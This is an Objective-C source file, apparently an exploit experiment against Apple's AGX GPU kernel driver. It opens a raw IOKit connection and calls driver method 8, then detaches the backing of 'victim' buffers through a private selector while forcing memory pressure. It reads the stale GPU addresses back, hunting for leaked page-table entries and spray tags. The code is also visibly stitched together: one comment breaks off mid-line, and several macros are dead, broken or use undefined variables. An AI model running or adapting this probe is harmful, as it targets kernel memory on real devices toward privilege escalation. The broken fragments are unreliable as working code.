// MTL4_DETACH — swarm-56 §5.1 decisive experiment, MTL4 oracle edition (T8150).
#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>

static FILE* lf;
static void logline(const char* fmt,...){char b[2048];va_list ap;va_start(ap,fmt);vsnprintf(b,sizeof b,fmt,ap);va_end(ap);fprintf(stderr,"%s",b);if(lf){fprintf(lf,"%s",b);fflush(lf);}}
static uint64_t readRecoveryCount(void){
    io_service_t acc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!acc) return 0;
    uint64_t rc=0;
    CFTypeRef ref=IORegistryEntryCreateCFProperty(acc,CFSTR("PerformanceStatistics"),kCFAllocatorDefault,0);
    if(ref&&CFGetTypeID(ref)==CFDictionaryGetTypeID()){
        CFNumberRef n=(CFNumberRef)CFDictionaryGetValue((CFDictionaryRef)ref,CFSTR("recoveryCount"));
        if(n) CFNumberGetValue(n,kCFNumberSInt64Type,&rc);
        CFRelease(ref);
    }
    IOObjectRelease(acc);
    return rc;
}
static io_connect_t gRaw=0;
static void getMem(uint64_t* freeP,uint64_t* compP){
    static mach_port_t h=0; if(!h) h=mach_host_self();
    static vm_statistics64_data_t v; static mach_msg_type_number_t c=HOST_VM_INFO64_COUNT;
    if(host_statistics64(h,HOST_VM_INFO64,(host_info64_t)&v,&c)==KERN_SUCCESS){
        if(freeP)*freeP=v.free_count; if(compP)*compP=v.compressor_page_count;
    }
}
static uint32_t mkRes(uint64_t* gvaOut,uint64_t* cpuOut){
    uint8_t rIn[0x100]={0};
    const uint8_t bb[]={0,0,0,0,0,0,0,0, 1,0,1,0,1,0,0,0, 1,1,0,1,0x30,0x04};
    memcpy(rIn,bb,sizeof(bb));
    uint64_t sz=0x40000;
    *(uint64_t*)(rIn+0x28)=sz; *(uint64_t*)(rIn+0x38)=sz;
    *(uint64_t*)(rIn+0x40)=sz; *(uint64_t*)(rIn+0x48)=sz;
    uint8_t rOut[0x200]={0}; size_t os=0x200;
    kern_return_t kr=IOConnectCallMethod(gRaw,8,NULL,0,rIn,0x100,NULL,NULL,rOut,&os);
    *gvaOut=*(uint64_t*)rOut; *cpuOut=*(uint64_t*)(rOut+8);
    uint32_t rid=*(uint32_t*)(rOut+0x24);
    logline("mkRes kr=%#x gva=%#llx cpu=%#llx rid=%u\n",kr,(unsigned long long)*gvaOut,(unsigned long long)*cpuOut,rid);
    return rid;
}

    static int parseTagMs(const char* t){const char* p=strchr(t,'=');return p?(int)atoi(p+1):0;}
    #define CLASSIFY2DEF(tag) do{ \
        uint32_t* dp=(uint32_t*)out.contents; int hh=0,zz=0,ss=0,oo=0; \
        for(NSUInteger i3=0;i3<N;i3++){uint32_t v3=dp[i3]; \
            if(v3==(CA|i3))hh++; else if(v3==0)zz++; \
            else if((v3&0xffff0000u)==0x51510000u)ss++; else oo++;} \
        if(hh==0&&zz==(int)N&&firstZero<0)firstZero=parseTagMs(tag); \
        if(ss>0&&firstSpray<0){firstSpray=parseTagMs(tag);} \
        logline("%s hit=%d zero=%d spraytag=%d other=%d w0=%08x\n",(tag),hh,zz,ss,oo,dp[0]); \
    }while(0)
int main(void){@autoreleasepool{
    NSString* docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"mtl4_detach.log"] UTF8String],"w");
    logline("MTL4_DETACH begin - swarm 5.1 decisive experiment on T8150\n");
    uint64_t rec0=readRecoveryCount();
    id<MTLDevice> dev=MTLCreateSystemDefaultDevice();
    if(!dev){logline("no dev\n");fclose(lf);return 1;}
    // raw connection FIRST (before Metal pool builds up: keep arena quiet)
    io_service_t svc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!svc||IOServiceOpen(svc,mach_task_self(),1,&gRaw)!=KERN_SUCCESS){logline("openRaw fail\n");fclose(lf);return 2;}
    if(svc)IOObjectRelease(svc);
    const NSUInteger N=64;
    __block int deallocFired=0; const size_t BYTES=N*4;
    const uint32_t CA=0x11110000u, CB=0x22220000u, CC=0xAAAA0000u;

    // pipeline via classic API
    id<MTLCommandQueue> cq=[dev newCommandQueue];
    NSString* src=@"#include <metal_stdlib>\nusing namespace metal;\n"
      "kernel void rd(device const uint* p[[buffer(0)]],device uint* o[[buffer(1)]],uint g[[thread_position_in_grid]]){o[g]=p[g];}\n";
    NSError* err=nil;
    id<MTLLibrary> lib=[dev newLibraryWithSource:src options:nil error:&err];
    if(!lib){logline("lib err: %s\n",err.localizedDescription.UTF8String);return 3;}
    id<MTLComputePipelineState> pso=[dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"rd"] error:&err];
    if(!pso){logline("pso err\n");return 3;}

    // MTL4 objects
    MTL4CommandQueueDescriptor* qd=[[MTL4CommandQueueDescriptor alloc] init];
    id<MTL4CommandQueue> m4q=[dev newMTL4CommandQueueWithDescriptor:qd error:&err];
    if(!m4q){logline("MTL4 queue err: %s\n",err.localizedDescription.UTF8String);return 4;}
    MTL4CommandAllocatorDescriptor* ald=[[MTL4CommandAllocatorDescriptor alloc] init];
    id<MTL4CommandAllocator> alloc=[dev newCommandAllocatorWithDescriptor:ald error:&err];
    if(!alloc){logline("allocator err: %s\n",err.localizedDescription.UTF8String);return 5;}
    MTL4ArgumentTableDescriptor* ad=[[MTL4ArgumentTableDescriptor alloc] init];
    ad.maxBufferBindCount=4;
    id<MTL4ArgumentTable> at=[dev newArgumentTableWithDescriptor:ad error:&err];
    if(!at){logline("argtable err: %s\n",err.localizedDescription.UTF8String);return 5;}

    // buffers
    id<MTLBuffer> v0=[dev newBufferWithLength:BYTES options:MTLResourceStorageModeShared]; // classic-owned ctrl
    id<MTLBuffer> out=[dev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    for(NSUInteger i=0;i<N;i++)((uint32_t*)v0.contents)[i]=CC|i;
    MTLGPUAddress v0g=[v0 gpuAddress];
    logline("ctrl v0 gpuAddress=%#llx\n",(unsigned long long)v0g);

    // simpler explicit helper (block above kept only for structure reference)
    #define FIRE(addr, tag) do{ \
        [at setAddress:(addr) atIndex:0]; \
        [at setAddress:(MTLGPUAddress)[out contents] atIndex:0]; \
    }while(0)
    // The setAddress for output: bind out's gpuAddress. Implement concretely:
    MTLGPUAddress outG=[out gpuAddress];
    #define FIRE2(addr) do{ \
        [at setAddress:(addr) atIndex:0]; \
        [at setAddress:outG atIndex:1]; \
        memset(out.contents,0,BYTES); \
        id<MTL4CommandBuffer> cb2=[dev newCommandBuffer]; \
        [cb2 beginCommandBufferWithAllocator:alloc]; \
        { \
            id<MTL4ComputeCommandEncoder> en2=[cb2 computeCommandEncoder]; \
            [en2 setComputePipelineState:pso]; \
            [en2 setArgumentTable:at]; \
            [en2 dispatchThreads:MTLSizeMake(N,1,1) threadsPerThreadgroup:MTLSizeMake(N,1,1)]; \
            [en2 endEncoding]; \
        } \
        [cb2 endCommandBuffer]; \
        [m4q commit:&cb2 count:1 options:nil]; \
        for(int w=0;w<5000;w++){ if(((volatile uint32_t*)out.contents)[0]!=0) break; usleep(10);} \
        usleep(500); \
    }while(0)
    #define CLASSIFY(tag,canexp) do{ \
        uint32_t* dp=(uint32_t*)out.contents; int hh=0,zz=0,oo=0; \
        for(NSUInteger i2=0;i2<N;i2++){uint32_t v2=dp[i2]; \
            if(v2==((canexp)|i2))hh++; else if(v2==0)zz++; else oo++;} \
        logline("%s hit=%d zero=%d other=%d w0=%08x w1=%08x\n",(tag),hh,zz,oo,dp[0],dp[1]); \
    }while(0)

    // E1 calibration: classic-owned buffer via MTL4 setAddress (v0's own gpuAddress)
    // (setResource path needs MTLResourceID; setAddress is the primitive we care about)

    // E-calib: GPU-touch v0 and out ONCE via classic encoder (report 5    // ===== 16e-style compressor-driving race (Run 193 recipe, KRW-free) =====
    // W1 baseline
    uint64_t f0=0,c0=0; getMem(&f0,&c0);
    logline("W1 baseline free=%llu pages (%.0fMB) comp=%llu (%.0fMB)\n",
            (unsigned long long)f0,f0*16384.0/1048576.0,(unsigned long long)c0,c0*16384.0/1048576.0);
    // W2: chunk cycling (compressor feeding). RSS stays low (munmap each).
    int rounds=0, detachDone=0;
    int pteHits=0, otherHits=0, zeroSeen=0, magicSeen=0;
    const int MAXR=220;              // 220 x 64MB = 14GB cycled budget
    id<MTLBuffer> vics[8]; MTLGPUAddress vG[8]; int vDet[8];
    for(int i=0;i<8;i++){vics[i]=nil;vG[i]=0;vDet[i]=0;}
    NSMutableArray* held=[NSMutableArray array];
    for(int r=0;r<MAXR && detachDone<8;r++){
        // hold one 64MB dirty chunk per round (16e pressure style)
        {
            size_t SZ=64<<20;
            uint8_t* m=(uint8_t*)mmap(NULL,SZ,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANON,-1,0);
            if(m!=MAP_FAILED){
                for(size_t o=0;o<SZ;o+=4096) m[o]=(uint8_t)(r+o);
                [held addObject:[NSValue valueWithPointer:m]];
            }
        }
        rounds++;
        uint64_t fr=0,cp=0; getMem(&fr,&cp);
        if(r%10==0)
            logline("W2 r=%d free=%.0fMB comp=%.0fMB detach=%d\n",r,fr*16384.0/1048576.0,cp*16384.0/1048576.0,detachDone);
        // W3: arm+detach when memory is LOW
        if(fr<3800 && detachDone<8){ // <60MB
            int i=detachDone;
            void* mem=malloc(BYTES);
            for(NSUInteger q=0;q<N;q++)((uint32_t*)mem)[q]=CA|(q&0xff);
            vics[i]=[dev newBufferWithBytesNoCopy:mem length:BYTES
                     options:MTLResourceStorageModeShared deallocator:^(void* p,size_t l){free(p);(void)l;}];
            vG[i]=[vics[i] gpuAddress];
            // GPU-touch via CLASSIC compute (resource-bound) then MTL4 gate
            {id<MTLCommandBuffer> cb=[cq commandBuffer];
             id<MTLComputeCommandEncoder> te=[cb computeCommandEncoder];
             [te setComputePipelineState:pso];
             [te setBuffer:vics[i] offset:0 atIndex:0];
             [te setBuffer:out offset:0 atIndex:1];
             [te dispatchThreads:MTLSizeMake(N,1,1) threadsPerThreadgroup:MTLSizeMake(N,1,1)];
             [te endEncoding]; [cb commit]; [cb waitUntilCompleted];}
            FIRE2(vG[i]);
            uint32_t* dp=(uint32_t*)out.contents;
            if(dp[0]==(CA|0)){
                SEL dbs=NSSelectorFromString(@"detachBacking");
                [vics[i] performSelector:dbs];
                vDet[i]=1; detachDone++;
                logline("W3 victim%d armed+detached @r=%d free=%.0fMB va=%#llx\n",
                        i,r,fr*16384.0/1048576.0,(unsigned long long)vG[i]);
            } else {
                logline("W3 victim%d GATE FAIL w0=%08x @r=%d\n",i,dp[0],r);
                vics[i]=nil; free(mem);
                break;
            }
        }
        // safety: stop cycling below 30MB
        if(fr<1900){logline("W2 safety stop free=%.0fMB\n",fr*16384.0/1048576.0);break;}
        // W4: sample all detached victims every round (light: 2 reads/victim)
        for(int i=0;i<detachDone;i++){
            if(!vDet[i]) continue;
            FIRE2(vG[i]);
            uint32_t* dp=(uint32_t*)out.contents;
            int mh=0,zh=0,ph=0,oh=0;
            for(NSUInteger q=0;q<N;q++){uint32_t v=dp[q];
                if(v==(CA|q))mh++;
                else if(v==0)zh++;
                else { oh++;
                    // PTE-ish: 16K-page leaf PTE low bits 0b11, attr bits set
                    if((v&0x3)==3 && (v&0x300)!=0) ph++; }
            }
            if(mh==(int)N)magicSeen++;
            else if(zh==(int)N)zeroSeen++;
            else{
                otherHits++;
                if(ph>0)pteHits++;
                logline("★ W4 r=%d vic%d MIXED m=%d z=%d pt=%d o=%d w0=%08x w1=%08x w2=%08x w3=%08x\n",
                        r,i,mh,zh,ph,oh,dp[0],dp[1],dp[2],dp[3]);
            }
        }
        uint64_t rc2=readRecoveryCount();
        if(rc2!=rec0){logline("W4 ABORT recDelta=%lld at r=%d\n",(long long)(rc2-rec0),r);break;}
    }
    logline("W2 done rounds=%d detachDone=%d magic=%d zero=%d other=%d pte=%d\n",
            rounds,detachDone,magicSeen,zeroSeen,otherHits,pteHits);
    // release victims
    for(int i=0;i<8;i++) vics[i]=nil;
    usleep(300000);
    // final pass on stale VAs after everything
    int latePte=0;
    for(int i=0;i<8;i++){
        if(!vDet[i]||vG[i]==0) continue;
        FIRE2(vG[i]);
        uint32_t* dp=(uint32_t*)out.contents;
        int mh=0,zh=0,ph=0,oh=0;
        for(NSUInteger q=0;q<N;q++){uint32_t v=dp[q];
            if(v==(CA|q))mh++; else if(v==0)zh++;
            else if((v&0x3)==3 && (v&0x300)!=0) ph++; else oh++;}
        if(ph>0){latePte++;
            logline("★ LATE vic%d PTE w0=%08x w1=%08x\n",i,dp[0],dp[1]);}
        else if(oh>0)
            logline("LATE vic%d other w0=%08x w1=%08x\n",i,dp[0],dp[1]);
    }
    logline("LATE total pte=%d\n",latePte);
        uint64_t recZ=readRecoveryCount();
    logline("FINAL recovery=%llu delta=%lld\n",(unsigned long long)recZ,(long long)(recZ-rec0));
    IOServiceClose(gRaw);
    fclose(lf);
    return 0;
}}
